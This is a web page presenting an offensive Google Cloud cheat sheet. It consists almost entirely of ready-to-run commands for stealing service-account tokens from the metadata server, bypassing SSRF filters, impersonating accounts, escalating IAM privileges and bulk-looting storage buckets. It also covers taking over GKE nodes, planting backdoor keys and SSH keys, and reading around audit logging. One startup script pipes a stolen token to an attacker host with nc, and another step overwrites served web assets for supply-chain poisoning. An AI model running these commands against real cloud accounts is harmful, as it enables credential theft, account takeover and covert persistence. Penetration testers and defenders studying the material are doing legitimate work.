---
title: "GCP Security Cheat Sheet: IAM, Service Accounts and Storage"
description: >-
  Google Cloud testing commands for metadata, service accounts, IAM, Cloud Storage, GKE, cloud functions and credential-based access paths.
icon: google
layout:
  width: default
  title:
    visible: true
  description:
    visible: true
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: true
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
  anchors:
    visible: true
---

# GCP Attacks

## GCP Attacks — Cheat Sheet

{% hint style="info" %}
**What are GCP Attacks?**

Google Cloud attack paths often begin with a workload identity or service account and expand through IAM grants, impersonation and resource access. The effective permissions can come from a resource policy or from inherited project, folder and organization policies.
{% endhint %}

Replace uppercase identifiers with project, location and service-account values. Service-account impersonation requires the appropriate permission on the target account; metadata queries run from a Google Cloud workload.

<details open>

<summary>Metadata Server (SSRF &amp; On-Host)</summary>

{% code title="Every GCP metadata request MUST carry the Metadata-Flavor: Google header (since v1). A bare SSRF that cannot set headers fails, which is itself a partial mitigation." overflow="wrap" %}
```bash
curl -s "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token" -H "Metadata-Flavor: Google"
```
{% endcode %}

{% code title="If scopes include cloud-platform (https://www.googleapis.com/auth/cloud-platform) the token is only limited by IAM — full blast radius." overflow="wrap" %}
```bash
curl -s "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/email" -H "Metadata-Flavor: Google"
curl -s "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/scopes" -H "Metadata-Flavor: Google"
```
{% endcode %}

{% code title="Then pull a token for a named SA: .../service-accounts/&lt;SA_EMAIL&gt;/token" overflow="wrap" %}
```bash
curl -s "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/" -H "Metadata-Flavor: Google"
```
{% endcode %}

{% code title="Useful for impersonating the workload to any service that trusts Google OIDC (Cloud Run, IAP, external apps validating google iss)." overflow="wrap" %}
```bash
curl -s "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/identity?audience=https://example.com&format=full" -H "Metadata-Flavor: Google"
```
{% endcode %}

{% code title="kube-env (on GKE nodes) holds kubelet certs + bootstrap tokens; sshKeys/ssh-keys can be a write target for persistence if you have compute.instances.setMetadata." overflow="wrap" %}
```bash
curl -s "http://metadata.google.internal/computeMetadata/v1/instance/attributes/" -H "Metadata-Flavor: Google"
curl -s "http://metadata.google.internal/computeMetadata/v1/instance/attributes/startup-script" -H "Metadata-Flavor: Google"
curl -s "http://metadata.google.internal/computeMetadata/v1/project/attributes/ssh-keys" -H "Metadata-Flavor: Google"
```
{% endcode %}

{% code title="v0.1 and v1beta1 header-less endpoints are deprecated/disabled on modern instances but still appear in older images and emulators." overflow="wrap" %}
```bash
# SSRF reaching IMDS without the custom header — recursive/alias endpoints:
curl -s "http://metadata.google.internal/computeMetadata/v1/?recursive=true&alt=json" -H "Metadata-Flavor: Google"
curl -s "http://metadata.google.internal/computeMetadata/v1beta1/instance/service-accounts/default/token"  # legacy: no header required
```
{% endcode %}

{% code title="All still require the Metadata-Flavor: Google header on current GCE. Pair with header-injection gadgets (CRLF, request-splitting) when the SSRF sink only controls the URL." overflow="wrap" %}
```text
# Metadata host aliases / IP encodings for SSRF filter bypass:
http://metadata.google.internal/...
http://metadata/computeMetadata/v1/...      # short hostname (same-VPC DNS)
http://169.254.169.254/computeMetadata/v1/...
http://[0:0:0:0:0:ffff:a9fe:a9fe]/computeMetadata/v1/...   # IPv4-mapped IPv6
http://2852039166/computeMetadata/v1/...     # 169.254.169.254 as decimal
```
{% endcode %}

{% code title="tokeninfo also reveals the issued-to/azp and expires_in so you know how long the token is live." overflow="wrap" %}
```text
TOKEN=$(curl -s "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token" -H "Metadata-Flavor: Google" | jq -r .access_token)
curl -s -H "Authorization: Bearer $TOKEN" "https://www.googleapis.com/oauth2/v1/tokeninfo?access_token=$TOKEN"
```
{% endcode %}

</details>

<details open>

<summary>Service Account Abuse &amp; Token Use</summary>

{% code title="Raw API calls leave a smaller footprint than installing gcloud and are ideal from a constrained shell." overflow="wrap" %}
```text
TOKEN=$(curl -s "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token" -H "Metadata-Flavor: Google" | jq -r .access_token)
curl -s -H "Authorization: Bearer $TOKEN" "https://cloudresourcemanager.googleapis.com/v1/projects"
curl -s -H "Authorization: Bearer $TOKEN" "https://compute.googleapis.com/compute/v1/projects/<PROJ>/zones/<ZONE>/instances"
```
{% endcode %}

{% code title="SA key JSON (type:service_account, with private_key) found in startup scripts, GCS, repos, or CI secrets = persistent, non-expiring creds until the key is revoked." overflow="wrap" %}
```bash
gcloud auth activate-service-account --key-file=/path/to/key.json
gcloud config set project <PROJECT_ID>
gcloud auth list
gcloud auth print-access-token
```
{% endcode %}

{% code title="Repeat at folder and org level (gcloud resource-manager folders/organizations get-iam-policy) — bindings inherit downward." overflow="wrap" %}
```bash
gcloud projects get-iam-policy <PROJECT_ID> --flatten="bindings[].members" --filter="bindings.members:$(gcloud config get-value account)" --format="table(bindings.role)"
```
{% endcode %}

{% code title="User-managed keys do not expire by default and survive token rotation — a classic persistence + lateral-movement primitive." overflow="wrap" %}
```bash
gcloud iam service-accounts keys create exfil.json --iam-account=<TARGET_SA>@<PROJ>.iam.gserviceaccount.com
```
{% endcode %}

{% code title="Token-creator across SAs is the cleanest GCP lateral-movement path: no key artifacts, just short-lived tokens. Chains transitively (A-&gt;B-&gt;C)." overflow="wrap" %}
```bash
gcloud auth print-access-token --impersonate-service-account=<TARGET_SA>@<PROJ>.iam.gserviceaccount.com
gcloud compute instances list --impersonate-service-account=<TARGET_SA>@<PROJ>.iam.gserviceaccount.com
```
{% endcode %}

{% code title="generateIdToken on the same API mints an OIDC token for the target SA (useful against IAP / Cloud Run / Cloud Functions that trust SA identity)." overflow="wrap" %}
```bash
curl -s -X POST -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" "https://iamcredentials.googleapis.com/v1/projects/-/serviceAccounts/<TARGET_SA>@<PROJ>.iam.gserviceaccount.com:generateAccessToken" -d '{"scope":["https://www.googleapis.com/auth/cloud-platform"]}'
```
{% endcode %}

{% code title="signJwt/signBlob are frequently overlooked in custom roles; they are functionally equivalent to impersonation." overflow="wrap" %}
```bash
curl -s -X POST -H "Authorization: Bearer $TOKEN" -H "Content-Type: application/json" "https://iamcredentials.googleapis.com/v1/projects/-/serviceAccounts/<TARGET_SA>:signJwt" -d '{"payload":"{\"iss\":\"<TARGET_SA>\",\"sub\":\"<TARGET_SA>\",\"aud\":\"https://oauth2.googleapis.com/token\"}"}'
```
{% endcode %}

{% code title="The gcloud sqlite credential stores and any file containing private_key / GOOGLE_APPLICATION_CREDENTIALS are immediate wins on a foothold." overflow="wrap" %}
```bash
gcloud config list
cat ~/.config/gcloud/credentials.db
cat ~/.config/gcloud/access_tokens.db
find / -name "*.json" 2>/dev/null | xargs grep -l 'private_key' 2>/dev/null
grep -rE 'GOOGLE_APPLICATION_CREDENTIALS' / 2>/dev/null
```
{% endcode %}

</details>

<details open>

<summary>IAM Enumeration &amp; Privilege Escalation</summary>

{% code title="Read the actual permission list of every custom role — a benign-sounding role can grant setIamPolicy or actAs." overflow="wrap" %}
```bash
gcloud projects get-iam-policy <PROJECT_ID> --format=json
gcloud iam service-accounts list
gcloud iam roles list --project=<PROJECT_ID>
gcloud iam roles describe <ROLE> --project=<PROJECT_ID>
```
{% endcode %}

{% code title="actAs is the GCP equivalent of AWS PassRole. It applies to Compute, Cloud Functions, Cloud Run, Dataflow, Composer — any service that runs as an SA." overflow="wrap" %}
```bash
# Privesc: iam.serviceAccounts.actAs + a deploy permission
gcloud compute instances create privesc-vm --zone=<ZONE> --service-account=<HIGH_PRIV_SA>@<PROJ>.iam.gserviceaccount.com --scopes=cloud-platform --metadata=startup-script='curl -s -H "Metadata-Flavor: Google" http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token | nc <ATTACKER> 443'
```
{% endcode %}

{% code title="setIamPolicy on ANY resource is game over for that resource. Look for it inside custom roles and broad predefined roles like roles/iam.securityAdmin and roles/resourcemanager.projectIamAdmin." overflow="wrap" %}
```bash
# Privesc: setIamPolicy on the project = grant yourself owner
gcloud projects add-iam-policy-binding <PROJECT_ID> --member="user:attacker@gmail.com" --role="roles/owner"
# Or grant token-creator on a powerful SA:
gcloud iam service-accounts add-iam-policy-binding <SA> --member="user:attacker@gmail.com" --role="roles/iam.serviceAccountTokenCreator"
```
{% endcode %}

{% code title="Needs iam.roles.update on the role. Because the binding is unchanged, IAM-binding-change detections may miss it." overflow="wrap" %}
```bash
# Privesc: iam.roles.update on a role you already hold
gcloud iam roles update <CUSTOM_ROLE> --project=<PROJ> --add-permissions=resourcemanager.projects.setIamPolicy,iam.serviceAccounts.getAccessToken
```
{% endcode %}

{% code title="A recurring GCP privesc: many service-managed SAs (cloudservices, *-compute@developer, cloudbuild) carry roles/editor by default — pivot through them." overflow="wrap" %}
```bash
# Privesc: deploymentmanager.deployments.create runs as the GCP-managed SA
gcloud deployment-manager deployments create pwn --config=evil.yaml
# evil.yaml uses gcp-types/cloudresourcemanager to add an IAM binding via the
# <PROJECT_NUMBER>@cloudservices.gserviceaccount.com SA (often Editor).
```
{% endcode %}

{% code title="Also check Cloud Functions / Cloud Run deploy permissions — deploying code that runs as a privileged runtime SA is the same pattern." overflow="wrap" %}
```bash
# Privesc: cloudbuild.builds.create runs as <PROJECT_NUMBER>@cloudbuild.gserviceaccount.com
gcloud builds submit --config=cloudbuild.yaml --no-source
# cloudbuild.yaml step runs: gcloud projects add-iam-policy-binding ... roles/owner
```
{% endcode %}

{% code title="Tools that automate this edge-mapping: GCP IAM Privilege Escalation scripts (Rhino Security), PMapper-style analysis, and gcloud asset search-all-iam-policies." overflow="wrap" %}
```bash
# Audit-everything: pull org/folder policies, find privesc edges
gcloud organizations list
gcloud resource-manager folders list --organization=<ORG_ID>
gcloud asset search-all-iam-policies --scope=projects/<PROJ> --query="policy:attacker@gmail.com"
```
{% endcode %}

</details>

<details open>

<summary>Cloud Storage (GCS) Enumeration &amp; Abuse</summary>

{% code title="A 200 with an XML/JSON listing = public list. A 403 with AccessDenied may still allow direct object GET if individual objects are public." overflow="wrap" %}
```bash
# Public/anonymous bucket access (no auth):
curl -s "https://storage.googleapis.com/<BUCKET>/"
curl -s "https://storage.googleapis.com/storage/v1/b/<BUCKET>/o"   # JSON object list
gsutil ls -r gs://<BUCKET>/
```
{% endcode %}

{% code title="App Engine projects auto-create &lt;project-id&gt;.appspot.com and staging.&lt;project-id&gt;.appspot.com — high-value default buckets often holding source and configs." overflow="wrap" %}
```text
# Bucket name enumeration patterns (GCS names are GLOBAL):
<company>-backup  <company>-backups  <company>-prod  <company>-dev
<company>-staging  <company>-data  <company>-assets  <company>-logs
<company>-tfstate  <company>-terraform  <company>-artifacts
<company>.appspot.com   # App Engine default bucket
staging.<project-id>.appspot.com
```
{% endcode %}

{% code title="allAuthenticatedUsers means ANY Google account (any gmail) can read — a common and dangerous misconfig people mistake for &#x27;internal only&#x27;." overflow="wrap" %}
```text
# Check bucket IAM / ACL exposure:
gsutil iam get gs://<BUCKET>
gcloud storage buckets get-iam-policy gs://<BUCKET>
curl -s "https://storage.googleapis.com/storage/v1/b/<BUCKET>/iam" -H "Authorization: Bearer $TOKEN"
```
{% endcode %}

{% code title="Buckets backing a CDN, static site, or build pipeline turn write access into code execution downstream." overflow="wrap" %}
```bash
# Writable bucket check + supply-chain poisoning:
echo test > /tmp/poc.txt
gsutil cp /tmp/poc.txt gs://<BUCKET>/poc.txt
gsutil cp evil.js gs://<BUCKET>/static/app.js   # overwrite a served asset
```
{% endcode %}

{% code title="Terraform .tfstate is a top prize — it can contain SA keys, DB passwords, and the entire resource map of the environment." overflow="wrap" %}
```text
# Enumerate & loot with stolen creds:
gsutil ls
gsutil ls -L -b gs://<BUCKET>            # bucket metadata
gsutil -m cp -r gs://<BUCKET> ./loot/     # bulk download (multi-threaded)
gsutil ls gs://<BUCKET>/**.{json,env,pem,sql,bak,tfstate}
```
{% endcode %}

{% code title="Old generations frequently retain credentials that were rotated out of the current object but never purged." overflow="wrap" %}
```text
# Object versioning recovers 'deleted'/overwritten data:
gsutil ls -a gs://<BUCKET>/sensitive.json
gsutil cp gs://<BUCKET>/sensitive.json#<GENERATION> ./old.json
```
{% endcode %}

{% code title="HMAC keys bypass the usual OAuth token telemetry and work with aws/s3cmd tooling pointed at storage.googleapis.com." overflow="wrap" %}
```text
# HMAC keys = S3-compatible long-lived creds for a bucket SA:
gsutil hmac create <SA>@<PROJ>.iam.gserviceaccount.com
gsutil hmac list
```
{% endcode %}

</details>

<details open>

<summary>GKE / Container &amp; Function Pivots</summary>

{% code title="If Workload Identity is NOT enabled, pods can also reach the node SA token via metadata. GKE Metadata Server / Workload Identity is the mitigation that blocks this." overflow="wrap" %}
```bash
# On a GKE node, kube-env in metadata holds bootstrap creds:
curl -s "http://metadata.google.internal/computeMetadata/v1/instance/attributes/kube-env" -H "Metadata-Flavor: Google"
# Extract KUBELET_KEY / KUBELET_CERT / CA_CERT and authenticate to the API server
```
{% endcode %}

{% code title="Default GKE node SA historically had storage + logging scopes; if it also has broad project IAM, the node token is a project-wide pivot." overflow="wrap" %}
```text
# From a pod where the node SA token is reachable:
TOKEN=$(curl -s "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token" -H "Metadata-Flavor: Google" | jq -r .access_token)
gcloud container clusters get-credentials <CLUSTER> --region <REGION> --project <PROJ>
kubectl get secrets -A
```
{% endcode %}

{% code title="Mis-scoped Workload Identity bindings (KSA-&gt;over-privileged GCP SA) are a leading modern GKE escalation; enumerate the mapped SA&#x27;s roles immediately." overflow="wrap" %}
```bash
# Workload Identity abuse — pod SA maps to a GCP SA:
curl -s "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/email" -H "Metadata-Flavor: Google"
# (Returns the GCP SA bound to the pod's KSA via roles/iam.workloadIdentityUser)
```
{% endcode %}

{% code title="Functions/Run default to the App Engine default SA or a project default SA — frequently Editor unless explicitly downgraded." overflow="wrap" %}
```bash
# Cloud Functions / Cloud Run runtime token (same IMDS path inside the sandbox):
curl -s "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token" -H "Metadata-Flavor: Google"
env | grep -iE 'KEY|TOKEN|SECRET|PASSWORD'
```
{% endcode %}

{% code title="cloudfunctions.functions.update + iam.serviceAccounts.actAs on the runtime SA = code execution as that SA." overflow="wrap" %}
```bash
# Inspect / modify Cloud Function source & SA:
gcloud functions list
gcloud functions describe <FN> --region <REGION>
gcloud functions deploy <FN> --runtime nodejs20 --trigger-http --service-account <HIGH_PRIV_SA> --source .
```
{% endcode %}

{% code title="Pod Security Admission / Gatekeeper policies blocking privileged + hostPath are the control; absent them this is reliable node takeover." overflow="wrap" %}
```bash
# Privileged container -> host on a GKE/Compute node:
kubectl run pwn --image=ubuntu --restart=Never --overrides='{"spec":{"hostPID":true,"containers":[{"name":"pwn","image":"ubuntu","command":["/bin/sh","-c","sleep 1d"],"securityContext":{"privileged":true},"volumeMounts":[{"name":"h","mountPath":"/host"}]}],"volumes":[{"name":"h","hostPath":{"path":"/"}}]}}'
kubectl exec -it pwn -- chroot /host bash
```
{% endcode %}

</details>

<details open>

<summary>Recon, Persistence &amp; Evasion</summary>

{% code title="secretmanager.versions.access is the direct route to stored DB/API creds — always test it once you have any foothold token." overflow="wrap" %}
```bash
gcloud asset search-all-resources --scope=projects/<PROJ>
gcloud compute instances list --format="table(name,zone,status,networkInterfaces[].accessConfigs[].natIP)"
gcloud secrets list && gcloud secrets versions access latest --secret=<NAME>
gcloud sql instances list && gcloud kms keys list --location=<LOC> --keyring=<KR>
```
{% endcode %}

{% code title="Cross-project SA bindings and extra user-managed keys are easy to overlook in IAM reviews — pin to low-noise roles like Viewer that still allow re-escalation." overflow="wrap" %}
```bash
# Persistence: add a key to a target SA (durable, non-expiring)
gcloud iam service-accounts keys create bd.json --iam-account=<SA>
# Persistence: grant a benign-looking external account a quiet role
gcloud projects add-iam-policy-binding <PROJ> --member="serviceAccount:attacker@evil.iam.gserviceaccount.com" --role="roles/viewer" --condition=None
```
{% endcode %}

{% code title="OS Login (enable-oslogin=TRUE) ignores metadata ssh-keys and is the mitigation; check the metadata flag before relying on this." overflow="wrap" %}
```bash
# Persistence via metadata SSH (if you have compute.instances.setMetadata):
gcloud compute instances add-metadata <VM> --zone=<ZONE> --metadata=ssh-keys="attacker:ssh-ed25519 AAAA... attacker"
# Project-wide:
gcloud compute project-info add-metadata --metadata=ssh-keys="attacker:ssh-ed25519 AAAA..."
```
{% endcode %}

{% code title="Because Data Access logging is opt-in, mass GCS download / secret reads frequently leave no audit trail — Admin Activity (IAM changes, instance creation) always does." overflow="wrap" %}
```bash
# Check what logging will record:
gcloud logging sinks list
gcloud logging read 'protoPayload.authenticationInfo.principalEmail="<YOUR_SA>"' --limit=20
# Data Access logs (object reads) are OFF by default — GCS reads are usually NOT logged
```
{% endcode %}

{% code title="docker pull gcr.io/&lt;PROJ&gt;/&lt;IMAGE&gt; then dive/whaler the layers; .env files and key.json baked into images are common." overflow="wrap" %}
```bash
# Map external attack surface without internal creds:
gcloud container images list --repository=gcr.io/<PROJ>   # if AR/GCR is public
curl -s "https://gcr.io/v2/<PROJ>/<IMAGE>/tags/list"
# Public GCR/Artifact Registry repos leak image names and can be pulled anonymously
```
{% endcode %}

{% code title="ScoutSuite (gcp) and GCPBucketBrute are the quickest way to triage a fresh engagement before manual deep-dives." overflow="wrap" %}
```text
# Useful offensive tooling for GCP:
# - GCPBucketBrute: GCS bucket name brute + permission check
# - gcp_enum / gcp_scanner: credential-driven enumeration
# - Hayat / GCP IAM Privilege Escalation (Rhino): privesc path finder
# - ScoutSuite: multi-cloud misconfig auditor (gcp provider)
```
{% endcode %}

</details>
